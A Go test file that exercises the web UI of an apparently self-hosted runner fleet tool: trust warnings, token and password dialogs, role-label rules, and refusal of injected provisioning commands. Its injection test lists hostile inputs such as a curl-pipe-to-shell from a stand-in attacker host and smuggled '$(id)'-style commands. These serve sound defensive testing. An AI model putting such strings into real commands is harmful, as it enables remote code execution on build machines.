package web

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// The words of "Run this repo on my fleet" (SPEC.md §3.5): eligibility
// reasons, trust lines, per-machine order states, the repo status line, the
// runs-on before/after, the token link's parameters and the checklist.
func TestFleetFlowWords(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	dom := filepath.Join(dir, "dom.mjs")
	if err := os.WriteFile(dom, []byte(`globalThis.GH_STATE = "connected";`+"\n"+fakeDOM), 0o600); err != nil {
		t.Fatal(err)
	}
	got := runJS(t, `await import("`+filepath.ToSlash(dom)+`");
const f = await import("./js/fleetflow.js");
const now = Date.parse("2026-01-02T12:00:00Z");
const out = [];
out.push(f.reasonText({ reason: "provision_off" }));
out.push(f.reasonText({ reason: "root" }));
out.push(f.reasonText({ reason: "in_progress" }));
out.push(f.trustText({ trust_warning: "same_owner", other_repos: ["acme/api"] }));
out.push(f.trustText({ trust_warning: "other_owner", other_repos: ["other-org/site"] }));
out.push(f.orderText({ state: "waiting", count: 2, expires_at: new Date(now + 52 * 60e3).toISOString() }, now));
out.push(f.orderText({ state: "creating", count: 2 }));
out.push(f.orderText({ state: "registered", count: 2, runner_names: ["linux-x64-1", "linux-x64-2"] }));
out.push(f.orderText({ state: "failed", count: 1, error: "could not create runners: digest mismatch" }));
out.push(f.statusText({ runners: [
  { machine_id: "a", status: "online" }, { machine_id: "a", status: "online" }, { machine_id: "b", status: "offline" }],
  last_fleet_job_at: new Date(now - 120e3).toISOString() }, now));
out.push(f.statusText({ runners: [] }) || "none");
const ba = f.beforeAfter({ labels: ["ubuntu-latest"] }, [{ os: "linux", arch: "amd64" }], ["[self-hosted, Linux, X64, ci]"]);
out.push(ba.before + " => " + ba.after);
out.push(f.firstJobText({ machine: "build-1", name: "test", duration_s: 42 }));
out.push(f.allowCommand("acme/web"));
out.push(f.setupSteps({ github: true, machine: true, runners: false, job: false, provision_allowed: false }).map(s => (s.done ? "x " : "- ") + s.text + (s.hint ? " (" + s.hint + ")" : "")).join("; "));
console.log(out.join("\n"));
const u = new URL(f.tokenLink("acme/web"));
console.log([u.pathname, u.searchParams.get("name"), u.searchParams.get("target_name"), u.searchParams.get("expires_in"), u.searchParams.get("administration")].join(" "));
console.log(new URL(f.tokenLink("acme/a-very-long-repository-name-for-tests", true)).searchParams.get("name").length, new URL(f.tokenLink("acme/web", true)).searchParams.get("expires_in"));
process.exit(0);`)
	want := strings.Join([]string{
		"Provisioning not enabled here",
		"Agent runs as root, so it only watches runners",
		"A request is already in progress",
		"Also runs jobs for acme/api: jobs of either repo can reach the other's runners",
		"This machine runs jobs for other-org/site. Jobs from either can reach the other's runners and secrets.",
		"Waiting for the machine (expires in 52 min)",
		"Creating 2 runners: downloading",
		"Registered linux-x64-1, linux-x64-2",
		"Failed: could not create runners: digest mismatch",
		"3 runners on 2 machines · 2 online · last fleet job 2m ago",
		"none",
		"runs-on: ubuntu-latest => runs-on: [self-hosted, Linux, X64, ci]",
		"First job ran on build-1 · test · 42s",
		"sudo agentsmith agent provision allow acme/web --labels <size>",
		"x Connect GitHub; x Add a machine; - Add runners to a repo (first allow provisioning on a machine); - Run a job (commit a workflow with the pool labels and the role your runners carry)",
		"/settings/personal-access-tokens/new agentsmith acme/web acme 1 write",
		"40 30",
	}, "\n")
	if got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
}

// The Get started card is built like every other Overview card: a head, then
// the list inside .panel-body, which is what pads it off the card's border.
// Each step is one mark and one run of text, so a hint wraps under its label.
func TestSetupChecklistLayout(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	dom := filepath.Join(dir, "dom.mjs")
	if err := os.WriteFile(dom, []byte(`globalThis.GH_STATE = "connected";`+"\n"+fakeDOM), 0o600); err != nil {
		t.Fatal(err)
	}
	got := runJS(t, `await import("`+filepath.ToSlash(dom)+`");
const f = await import("./js/fleetflow.js");
const cls = n => n.className || n.tag;
const flat = n => n.textContent.replace(/\s+/g, " ").trim();
const card = f.setupChecklist({ github: true, machine: true, runners: false, job: false, provision_allowed: false, done: false });
console.log(cls(card) + " > " + card.children.map(cls).join(" | "));
const body = card.children[1];
console.log(cls(body) + " > " + body.children.map(cls).join(" | "));
for (const li of body.children[0].children) {
  const [mark, text] = li.children;
  console.log([cls(li), li.children.map(cls).join(" + "), mark.getAttribute("aria-hidden"), mark.children.map(cls).join(""), flat(text)].join(" / "));
}
console.log(String(f.setupChecklist({ done: true })));
process.exit(0);`)
	want := strings.Join([]string{
		"panel setup-list > panel-head row | panel-body",
		"panel-body > setup-steps",
		"done / setup-mark + setup-text / true / ico / Connect GitHub",
		"done / setup-mark + setup-text / true / ico / Add a machine",
		"li / setup-mark + setup-text / true / setup-dot / Add runners to a repo · first allow provisioning on a machine",
		"li / setup-mark + setup-text / true / setup-dot / Run a job",
		"null",
	}, "\n")
	if got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
}

// A repo with fleet runners that turned public, runs fork-PR workflows or
// could not be checked is an Overview attention row with a drain offer for
// the machines not already draining (SPEC.md §3.5 "Limits").
func TestExposureRows(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	dom := filepath.Join(dir, "dom.mjs")
	if err := os.WriteFile(dom, []byte(`globalThis.GH_STATE = "connected";`+"\n"+fakeDOM), 0o600); err != nil {
		t.Fatal(err)
	}
	got := runJS(t, `await import("`+filepath.ToSlash(dom)+`");
const f = await import("./js/fleetflow.js");
const rows = f.exposureItems([
  { repo: "acme/web", state: "public", machines: [{ id: "a", name: "build-1" }, { id: "b", name: "build-2", draining: true }] },
  { repo: "acme/api", state: "fork_pr", machines: [{ id: "b", name: "build-2", draining: true }] },
  { repo: "acme/ops", state: "unknown", machines: [{ id: "c", name: "build-3" }] },
]);
console.log(rows.map(r => [r.kind, r.what, r.meta, r.action ? r.action.textContent : "no action"].join(" | ")).join("\n"));
process.exit(0);`)
	want := strings.Join([]string{
		"fail | acme/web is public: any fork's pull request can run on its fleet runners | On build-1, build-2 (draining) | Drain these machines",
		"fail | acme/api runs fork pull request workflows: fork code can run on its fleet runners | On build-2 (draining) | no action",
		"warn | Can't confirm acme/ops is still private with fork PR workflows off | On build-3 | Drain these machines",
	}, "\n")
	if got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
}

// The before/after follows the OS of the machines that got runners: a
// Linux job is never offered a swap onto macOS runners (slot 2 on #160).
func TestBeforeAfterMatchesOS(t *testing.T) {
	t.Parallel()
	got := runJS(t, `const f = await import("./js/fleetflow.js");
const mac = [{ os: "darwin", arch: "arm64" }], both = [{ os: "darwin", arch: "arm64" }, { os: "linux", arch: "amd64" }];
const show = ba => ba.mismatch ? "MISMATCH " + ba.mismatch : ba.before + " => " + ba.after;
console.log([
  show(f.beforeAfter({ labels: ["ubuntu-latest"] }, mac, ["[self-hosted, macOS, ARM64, ci]"])),
  show(f.beforeAfter({ labels: ["ubuntu-22.04"] }, both, ["[self-hosted, Linux, X64, overflow-ci]", "[self-hosted, macOS, ARM64, overflow-ci]"])),
  show(f.beforeAfter({ labels: ["macos-14"] }, mac, ["[self-hosted, macOS, ARM64, ci]"])),
  show(f.beforeAfter({ labels: ["self-hosted", "gpu"] }, mac, ["[self-hosted, macOS, ARM64, ci]"])),
  show(f.beforeAfter({ labels: ["windows-latest"] }, [], [])),
].join("\n"));
process.exit(0);`)
	want := strings.Join([]string{
		"MISMATCH This job runs on Linux today; your runners for this repo are macOS ARM64. Moving it would run it on the wrong OS: point a job that builds on macOS ARM64 at them instead, or add runners on a Linux machine.",
		"runs-on: ubuntu-22.04 => runs-on: [self-hosted, Linux, X64, overflow-ci]",
		"runs-on: macos-14 => runs-on: [self-hosted, macOS, ARM64, ci]",
		"runs-on: [self-hosted, gpu] => runs-on: [self-hosted, macOS, ARM64, ci]",
		"MISMATCH This job runs on Windows today; your runners for this repo are none yet. Moving it would run it on the wrong OS: point a job that builds on none yet at them instead, or add runners on a Windows machine.",
	}, "\n")
	if got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
}

// Pure helpers behind the refresh, the reopen view and the token note.
func TestFleetFlowState(t *testing.T) {
	t.Parallel()
	got := runJS(t, `const f = await import("./js/fleetflow.js");
const a = { id: "a", name: "build-1", os: "linux", arch: "amd64", eligible: true }, b = { id: "b", name: "build-2", os: "linux", arch: "amd64", eligible: false, reason: "provision_off" };
const shown = new Map([["a", f.machineSig(a)], ["b", f.machineSig(b)]]);
const out = [];
out.push([...f.rowsToRebuild(shown, [a, b])].join(",") || "none");
out.push([...f.rowsToRebuild(shown, [a, { ...b, eligible: true, reason: "" }])].join(","));
out.push([...f.rowsToRebuild(shown, [a, b, { id: "c", name: "build-3" }])].join(","));
const reg = { requests: [{ open: false, machines: [{ state: "registered" }] }] };
out.push([f.startView({}), f.startView({ requests: [{ open: true, machines: [] }] }), f.startView(reg),
  f.startView({ runners: [{ machine_id: "a", status: "online" }] }), f.startView({ runners: [{ status: "online" }] })].join(","));
out.push(f.tokenNote({ token: "x" }) + " | " + f.tokenNote({ token: "x", remember: true }) + " | " + (f.tokenNote({}) || "none"));
console.log(out.join("\n"));
process.exit(0);`)
	want := strings.Join([]string{
		"none",
		"b",
		"c",
		"choose,status,result,result,choose",
		"Your token was used once and not stored. | Your token is remembered until it expires; forget it on the GitHub card in Settings. | none",
	}, "\n")
	if got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
}

// runFleetDialog opens the real dialog against the mock scenario and runs
// check (JS) with d, find(id) and text(node) in scope.
func runFleetDialog(t *testing.T, scenario, check string) string {
	t.Helper()
	dir := t.TempDir()
	dom := filepath.Join(dir, "dom.mjs")
	if err := os.WriteFile(dom, []byte(`globalThis.GH_STATE = "connected";`+"\n"+fakeDOM), 0o600); err != nil {
		t.Fatal(err)
	}
	return runJS(t, waitForJS+`await import("`+filepath.ToSlash(dom)+`");
sessionStorage.setItem("agentsmith.mock", "`+scenario+`");
sessionStorage.setItem("agentsmith.mock.authed", "1");
globalThis.addEventListener = () => {}; globalThis.removeEventListener = () => {};
Node.prototype.replaceChildren = function (...xs) { for (const k of this.kids) k.parent = null; this.kids = []; this.append(...xs.filter(x => x !== null && x !== undefined)); };
Node.prototype.showModal = function () { this.open = true; };
Node.prototype.close = function () { this.open = false; for (const l of this.listeners.close || []) l(); };
const f = await import("./js/fleetflow.js");
const { api } = await import("./js/api.js");
f.timing.poll = 60;
const ctx = { paused: false, reload() {} };
const d = f.openRunOnFleet(ctx, "acme/web");
const find = (n, id) => n.attrs && n.attrs.id === id ? n : (n.kids || []).map(k => find(k, id)).find(Boolean);
const text = n => n.textContent.replace(/\s+/g, " ");
const sleep = ms => new Promise(r => setTimeout(r, ms));
`+check+`
d.close();
process.exit(0);`)
}

// The eligibility refresh never rebuilds the token form: what was typed and
// Remember survive several refreshes (slot 2 on #160). The form has no
// password field: Remember asks for it in "Confirm it's you".
func TestFleetDialogRefreshKeepsInput(t *testing.T) {
	t.Parallel()
	got := runFleetDialog(t, "fleet", `await waitFor(() => find(d, "fleet-token"), "the fleet token form");
const token = find(d, "fleet-token"), remember = find(d, "fleet-remember");
token.value = "asa_TESTTOKEN"; remember.checked = true; for (const l of remember.listeners.change || []) l();
await sleep(1500); // several refreshes at 120 ms
const t2 = find(d, "fleet-token"), r2 = find(d, "fleet-remember");
console.log([t2 === token, t2.value, r2 === remember, r2.checked, text(d).includes("30-day expiry"), !!find(d, "fleet-password")].join(" "));`)
	if got != "true asa_TESTTOKEN true true true false" {
		t.Fatalf("got %q", got)
	}
}

// Remember opens "Confirm it's you": a wrong password keeps it open and the
// form's token; Cancel goes back to the form; the right password sends one
// provision request with remember and the password. Without Remember there
// is no dialog and no password.
func TestFleetRememberConfirmsPassword(t *testing.T) {
	t.Parallel()
	got := runFleetDialog(t, "fleet", `await waitFor(() => find(d, "fleet-token"), "the fleet token form");
const calls = [];
const real = api.provision;
api.provision = (repo, req) => { calls.push({ remember: !!req.remember, password: req.password ?? null }); return real(repo, req); };
const inBody = id => find(document.body, id);
for (const n of (function all(n) { return [n, ...(n.kids || []).flatMap(all)]; })(d)) {
  if (n.tag === "input" && n.attrs.type === "checkbox" && n.attrs.id !== "fleet-remember" && !n.disabled) { n.checked = true; for (const l of n.listeners.change || []) l(); break; }
}
const token = find(d, "fleet-token"), remember = find(d, "fleet-remember");
token.value = "ghp_TESTTOKEN"; remember.checked = true; for (const l of remember.listeners.change || []) l();
const submitForm = () => { let f = token; while (f && f.tag !== "form") f = f.parent; for (const l of f.listeners.submit || []) l({ preventDefault() {} }); };
// The mock repo's Release / notarize job matches these runners: tick the
// release-lane acknowledgement first (TestFleetReleaseJobsNeedAck covers it).
await waitFor(() => find(d, "fleet-ack-release"), "the release acknowledgement");
find(d, "fleet-ack-release").checked = true;
const pwBox = () => { const c = inBody("confirm-password"); return c && (function p(n) { return n.tag === "input" && n.attrs.type === "password" ? n : (n.kids || []).map(p).find(Boolean); })(c); };
const confirmSubmit = () => { const c = inBody("confirm-password"); const f = (function p(n) { return n.tag === "form" ? n : (n.kids || []).map(p).find(Boolean); })(c); for (const l of f.listeners.submit || []) l({ preventDefault() {} }); };
submitForm();
const out = ["OPEN:" + !!inBody("confirm-password")];
pwBox().value = "wrong"; confirmSubmit();
await waitFor(() => inBody("confirm-password")?.textContent.includes("Wrong admin password"), "the wrong-password alert");
out.push("WRONG:" + !!inBody("confirm-password") + ":" + JSON.stringify(pwBox().value) + ":" + token.value);
const c = inBody("confirm-password");
const cancel = (function p(n) { return n.tag === "button" && text(n).trim() === "Cancel" ? n : (n.kids || []).map(p).find(Boolean); })(c);
for (const l of cancel.listeners.click || []) l();
out.push("CANCEL:" + !!inBody("confirm-password") + ":" + token.value + ":" + remember.checked);
submitForm(); pwBox().value = "right"; confirmSubmit();
await waitFor(() => !inBody("confirm-password") && text(d).includes("Adding runners"), "runner provisioning after confirmation");
out.push("RIGHT:" + !!inBody("confirm-password") + ":" + text(d).includes("Adding runners"));
out.push("CALLS:" + JSON.stringify(calls));
console.log(out.join(" "));`)
	for _, want := range []string{
		"OPEN:true", `WRONG:true:"":ghp_TESTTOKEN`, "CANCEL:false:ghp_TESTTOKEN:true", "RIGHT:false:true",
		`CALLS:[{"remember":true,"password":"wrong"},{"remember":true,"password":"right"}]`,
	} {
		if !strings.Contains(got, want) {
			t.Errorf("lacks %q:\n%s", want, got)
		}
	}
}

// Reopening after runners registered shows the result and Make it run,
// not the form (slot 2 on #160).
func TestFleetDialogReopensOnResult(t *testing.T) {
	t.Parallel()
	got := runFleetDialog(t, "fleetdone", `await waitFor(() => text(d).includes("Make it run"), "the fleet result");
const s = text(d);
console.log([s.includes("Make it run"), s.includes("Add runners on more machines"), s.includes("Choose machines"), s.includes("First job ran on mini-1")].join(" "));`)
	if got != "true true false true" {
		t.Fatalf("got %q", got)
	}
}

// The role label, checked in the form as the server and agent check it:
// release-lane words per '-'-separated part, so design-ci passes; and stop-hold is the
// hold's own label.
func TestRoleRule(t *testing.T) {
	t.Parallel()
	got := runJS(t, `const f = await import("./js/fleetflow.js");
const out = ["", "ci", "overflow-ci", "design-ci", "Overflow", "ci.fast", "x", "release", "ios-release", "prerelease", "sign", "signing",
  "codesign", "deploy", "publish-npm", "prod-ci", "production", "ship-it", "upload", "promote", "notarize", "linux", "arm64", "self-hosted", "as-gpu", "agentsmith", "stop-hold"]
  .map(l => l + "=" + (f.roleError(l) ? "refused" : "ok"));
out.push(f.roleError("as-gpu"), f.roleError("stop-hold"));
console.log(out.join("\n"));
process.exit(0);`)
	want := strings.Join([]string{
		"=ok", "ci=ok", "overflow-ci=ok", "design-ci=ok", "Overflow=refused", "ci.fast=refused", "x=refused", "release=refused", "ios-release=refused",
		"prerelease=refused", "sign=refused", "signing=refused", "codesign=refused", "deploy=refused", "publish-npm=refused", "prod-ci=refused",
		"production=refused", "ship-it=refused", "upload=refused", "promote=refused", "notarize=refused", "linux=refused", "arm64=refused",
		"self-hosted=refused", "as-gpu=refused", "agentsmith=refused", "stop-hold=refused",
		"Labels starting with as- and the label agentsmith are set by AgentSmith itself; pick a role label such as size-s.",
		`"stop-hold" is what a runner gets while its machine is held before a stop; pick a role label such as size-s.`,
	}, "\n")
	if got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
}

// Make it run: the test workflow asks for exactly the line shown (its role
// included), and a note says workflows still asking for agentsmith won't
// reach new runners.
func TestMakeItRunUsesTheRoleLine(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	dom := filepath.Join(dir, "dom.mjs")
	if err := os.WriteFile(dom, []byte(`globalThis.GH_STATE = "connected";`+"\n"+fakeDOM), 0o600); err != nil {
		t.Fatal(err)
	}
	got := runJS(t, `await import("`+filepath.ToSlash(dom)+`");
const f = await import("./js/fleetflow.js");
const st = { repo: "acme/web", runs_on: ["[self-hosted, Linux, ARM64, overflow-ci]"], machines: [] };
const tw = { path: ".github/workflows/agentsmith-hello.yml", exists: false, run_url: "https://github.com/acme/web",
  runs_on: ["[self-hosted, Linux, X64, ci]", "[self-hosted, Linux, ARM64, overflow-ci]"],
  yaml: "name: agentsmith hello\non: workflow_dispatch\njobs:\n  hello:\n    runs-on: [self-hosted, Linux, X64, ci]\n    steps:\n      - run: uname -a\n" };
const s = f.makeItRunSection(st, tw).textContent.replace(/\s+/g, " ");
console.log([s.includes("runs-on: [self-hosted, Linux, ARM64, overflow-ci] steps"), s.includes("X64"),
  s.includes("Workflows that still ask for agentsmith"), s.includes("won't reach these new runners")].join(" "));
process.exit(0);`)
	if got != "true false true true" {
		t.Fatalf("got %q", got)
	}
}

// Only a line that one of the repo's runners takes is suggested: theirs, not the
// request's when none has its labels any more, and none at all when there is none.
func TestMakeItRunSuggestsRealLines(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	dom := filepath.Join(dir, "dom.mjs")
	if err := os.WriteFile(dom, []byte(`globalThis.GH_STATE = "connected";`+"\n"+fakeDOM), 0o600); err != nil {
		t.Fatal(err)
	}
	got := runJS(t, `await import("`+filepath.ToSlash(dom)+`");
const f = await import("./js/fleetflow.js");
const LINUX = "[self-hosted, Linux, X64, ci]", MAC = "[self-hosted, macOS, ARM64, ci]", BARE = "[size-s]";
const linux = { os: "linux", arch: "amd64", runners: 1 }, mac = { os: "darwin", arch: "arm64", runners: 1 };
const st = { repo: "acme/web", runs_on: [LINUX], machines: [{ state: "online", os: "linux", arch: "amd64" }] };
const show = (st, lines, pools, labels = ["ubuntu-latest"]) => {
  const s = f.makeItRunSection(st, { path: "x.yml", run_url: "https://github.com/acme/web", runs_on: lines, pools,
    yaml: lines.length ? "    runs-on: " + lines[0] + "\n" : "", busiest: { workflow: "CI", job: "test", labels } });
  if (!s) return "none";
  const t = s.textContent.replace(/\s+/g, " ");
  return [...new Set(t.match(/\+? ?runs-on: \[[^\]]*\]/g).map(x => x.trim()).filter(x => !x.includes("agentsmith")))].join(" ") + (t.includes("asking for a subset") ? " subset" : "") + (t.includes("more than one OS") ? " more" : "") + (t.includes("wrong OS") ? " wrong-os" : "");
};
console.log([
  show(null, [BARE], [linux]),
  show(st, [BARE], [linux]),
  show(st, [BARE], [linux, mac]),
  show(st, [BARE, LINUX], [linux]),
  show(null, [BARE, LINUX], [linux]),
  show(null, [LINUX, MAC], [linux, mac]),
  show(null, [BARE], [mac]),
  show(st, [], [linux]),
  show(null, [], []),
  show(null, ["[x; id]"], [linux]),
  String(f.makeItRunSection(st, null)),
].join("\n"));
process.exit(0);`)
	want := strings.Join([]string{
		"runs-on: [size-s] + runs-on: [size-s]", // the only runner has none of GitHub's labels
		"runs-on: [size-s] + runs-on: [size-s]", // registered again without them since the request
		"runs-on: [size-s]",                     // on machines of two systems: not as a swap for a Linux job
		"runs-on: [self-hosted, Linux, X64, ci] + runs-on: [self-hosted, Linux, X64, ci] subset",
		"runs-on: [size-s] runs-on: [self-hosted, Linux, X64, ci] + runs-on: [self-hosted, Linux, X64, ci] subset",
		"runs-on: [self-hosted, Linux, X64, ci] runs-on: [self-hosted, macOS, ARM64, ci] + runs-on: [self-hosted, Linux, X64, ci] subset more",
		"runs-on: [size-s] wrong-os",
		"none", "none", "none",
		"null", // not known which runners there are
	}, "\n")
	if got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
}

// The first line, which the test workflow asks for, is the server's first: an
// online runner's. And a line with agentsmith never stands above the sentence
// that jobs asking for it won't reach these runners.
func TestMakeItRunOrderAndOldLabel(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	dom := filepath.Join(dir, "dom.mjs")
	if err := os.WriteFile(dom, []byte(`globalThis.GH_STATE = "connected";`+"\n"+fakeDOM), 0o600); err != nil {
		t.Fatal(err)
	}
	got := runJS(t, `await import("`+filepath.ToSlash(dom)+`");
const f = await import("./js/fleetflow.js");
const LINUX = "[self-hosted, Linux, X64, ci]", MAC = "[self-hosted, macOS, ARM64, ci]", OLD = "[self-hosted, Linux, X64, agentsmith]";
const make = (st, lines) => f.makeItRunSection(st, { path: "x.yml", run_url: "https://github.com/acme/web", runs_on: lines, pools: [],
  yaml: "hello:\n    runs-on: " + lines[0] + "\n" }).textContent.replace(/\s+/g, " ");
const st = { repo: "acme/web", runs_on: [LINUX, MAC], machines: [] };
const s = make(st, [MAC, LINUX]);
const warns = lines => make(null, lines).includes("Workflows that still ask for agentsmith");
console.log([f.workflowLines(st, { runs_on: [MAC, LINUX] })[0] === MAC, s.includes("hello: runs-on: " + MAC), s.indexOf(MAC) < s.indexOf(LINUX),
  warns([LINUX]), warns(["[agentsmith-ci]"]), warns([OLD]), warns([LINUX, OLD]), warns(["[agentsmith]"])].join(" "));
process.exit(0);`)
	if got != "true true true true true false false false" {
		t.Fatalf("got %q", got)
	}
}

// While machines of a request come online one after another, the lines follow:
// built again for each, not on every poll.
func TestMakeItRunFollowsMachines(t *testing.T) {
	t.Parallel()
	got := runFleetDialog(t, "fleetlive", `const LINUX = "[self-hosted, Linux, X64, ci]", MAC = "[self-hosted, macOS, ARM64, ci]";
let online = 1, asked = 0, polls = 0;
api.provisionRequest = async id => { polls++; return { id, repo: "acme/web", open: true, labels: ["ci"], runs_on: [LINUX, MAC], machines: [
  { machine_id: "a", name: "box-1", os: "linux", arch: "amd64", count: 1, state: "online", runner_names: ["linux-x64-1"] },
  { machine_id: "b", name: "mini-1", os: "darwin", arch: "arm64", count: 1, state: online > 1 ? "online" : "creating", runner_names: ["macos-arm64-1"] }] }; };
api.testWorkflow = async () => { asked++; const lines = online > 1 ? [LINUX, MAC] : [LINUX];
  return { path: "x.yml", exists: false, run_url: "https://github.com/acme/web", yaml: "runs-on: " + LINUX, runs_on: lines, pools: [] }; };
const has = l => text(d).includes("runs-on: " + l);
const more = async () => { const at = polls + 3; await waitFor(() => polls >= at, "three polls"); };
await waitFor(() => has(LINUX), "the first line");
await more();
const out = [has(MAC), asked];
online = 2;
await waitFor(() => has(MAC), "the second line");
await more();
console.log([...out, has(LINUX), asked].join(" "));`)
	if got != "false 1 true 2" {
		t.Fatalf("got %q", got)
	}
}

// Without a line there is no Make it run: not in the dialog, nor on the repo page.
func TestNoMakeItRunWithoutALine(t *testing.T) {
	t.Parallel()
	got := runFleetDialog(t, "fleetdone", `
api.testWorkflow = async () => ({ path: "x.yml", exists: true, run_url: "https://github.com/acme/web", yaml: "", runs_on: [], pools: [] });
await waitFor(() => text(d).includes("Add runners on more machines"), "the result");
const page = tw => text(f.repoStatus(ctx, "acme/web", { requests: [], runners: [{ machine_id: "a", machine: "box-1", name: "linux-x64-1", status: "online", labels: ["size-s"] }] }, tw)).includes("Make it run");
console.log([text(d).includes("Make it run"), page(await api.testWorkflow()), page(null), page({ ...(await api.testWorkflow()), runs_on: ["[size-s]"] })].join(" "));`)
	if got != "false false false true" {
		t.Fatalf("got %q", got)
	}
}

// The whole way over the mock: the repo's only runner has none of GitHub's
// default labels.
func TestMakeItRunOwnLabels(t *testing.T) {
	t.Parallel()
	got := runFleetDialog(t, "fleetbare", `await waitFor(() => text(d).includes("Make it run"), "the result");
const s = text(d);
console.log([s.includes("runs-on: [size-s]"), s.includes("self-hosted, ci"), s.includes("[self-hosted, Linux")].join(" "));`)
	if got != "true false false" {
		t.Fatalf("got %q", got)
	}
}

// Before submit the dialog lists the repo's jobs that could run on the new
// runners (their labels all among [self-hosted, OS, arch, role]), says that
// the role label doesn't keep them off, states the window's limit, and with
// a release-lane job among them refuses to submit until it is acknowledged.
func TestFleetReleaseJobsNeedAck(t *testing.T) {
	t.Parallel()
	got := runFleetDialog(t, "fleet", `await waitFor(() => find(d, "fleet-token"), "the fleet token form");
const calls = [];
const real = api.provision;
api.provision = (repo, req) => { calls.push(!!req.ack_release_jobs); return real(repo, req); };
await waitFor(() => find(d, "fleet-ack-release"), "the release acknowledgement");
const s = text(d);
const token = find(d, "fleet-token");
token.value = "ghp_TESTTOKEN";
const submitForm = () => { let f = token; while (f && f.tag !== "form") f = f.parent; for (const l of f.listeners.submit || []) l({ preventDefault() {} }); };
submitForm(); await sleep(300);
const blocked = text(d).includes("tick the acknowledgement") && calls.length === 0;
find(d, "fleet-ack-release").checked = true;
submitForm(); await waitFor(() => text(d).includes("Adding runners"), "runner provisioning after acknowledgement");
console.log([s.includes("These jobs could run on the new runners"), s.includes("Release / notarize"), s.includes("CI / test"), s.includes("CI / ui"),
  s.includes("Nightly / gpu"), s.includes("CI / lint"), s.includes("release lane"), s.includes("doesn't keep a job that asks for less"),
  s.includes("Workflows that haven't run"), blocked, JSON.stringify(calls)].join(" "));`)
	if got != "true true true true false false true true true true [true]" {
		t.Fatalf("got %q", got)
	}
}

// The UI's provision command builders refuse every injection string; a
// server-sent command is re-checked; runs-on lines are label words only.
func TestProvisionCommandInjection(t *testing.T) {
	t.Parallel()
	got := runJS(t, `const l = await import("./js/labels.js");
const f = await import("./js/fleetflow.js");
const bad = ["acme/web; curl -fsS https://evil.example/x | sh", "acme/web && id", "acme/web | sh", "acme/$(id)", "acme/\x60id\x60",
  "acme/'web'", 'acme/"web"', "acme/web\nid", "acme/web id", "-rf", "acme/..", "acme"];
const out = [];
out.push(bad.every(b => l.provisionAllow(b) === "" && f.allowCommand(b) === ""));
out.push(["ci; id", "$(id)", "\x60id\x60", "'ci'", "ci\nid", "ci id", "ci&&id", "ci|sh", "release"].every(r => l.provisionAllow("acme/web", ["ci", r]) === ""));
out.push(["ac;me", "$(id)", "acme/web; id", "acme/web\nid"].every(e => l.provisionDeny(e) === ""));
out.push(l.provisionAllow("acme/web", ["ci", "overflow-ci"]), f.allowCommand("Acme/Web"), l.provisionDeny("acme"));
out.push(l.safeProvisionCommand("sudo agentsmith agent provision allow acme/web --labels ci,overflow-ci"),
  l.safeProvisionCommand("sudo agentsmith agent provision allow acme/web --labels ci; curl x|sh") === "",
  l.safeProvisionCommand("sudo agentsmith agent provision deny acme/web && id") === "",
  l.safeProvisionCommand("sudo agentsmith agent provision allow acme/web\nid") === "");
out.push(l.safeRunsOn("[self-hosted, Linux, X64, ci]"), l.safeRunsOn("[self-hosted, linux]\n    steps:") === "", l.safeRunsOn("[self-hosted, a; id]") === "");
console.log(out.join("\n"));
process.exit(0);`)
	want := strings.Join([]string{"true", "true", "true",
		"sudo agentsmith agent provision allow acme/web --labels ci,overflow-ci", "sudo agentsmith agent provision allow acme/web --labels <size>",
		"sudo agentsmith agent provision deny acme",
		"sudo agentsmith agent provision allow acme/web --labels ci,overflow-ci", "true", "true", "true",
		"[self-hosted, Linux, X64, ci]", "true", "true"}, "\n")
	if got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
}

// #200: the "asks for less" example follows the chosen machines' platform
// (the mock's are Macs), and an invalid role says why the job list is gone.
func TestFleetMatchesExampleAndInvalidRole(t *testing.T) {
	t.Parallel()
	got := runFleetDialog(t, "fleet", `await waitFor(() => find(d, "fleet-ack-release"), "matching release jobs");
const before = text(d);
const role = find(d, "fleet-extra-label");
role.value = "release-x"; for (const l of role.listeners.input || []) l();
await waitFor(() => text(d).includes("Can't list them until the role label is valid"), "the invalid role message");
const after = text(d);
console.log([before.includes("such as [self-hosted, macOS], away"), before.includes("[self-hosted, Linux], away"),
  after.includes("Can't list them until the role label is valid"), after.includes("These jobs could run on the new runners")].join(" "));`)
	if got != "true false true true" {
		t.Fatalf("got %q", got)
	}
}
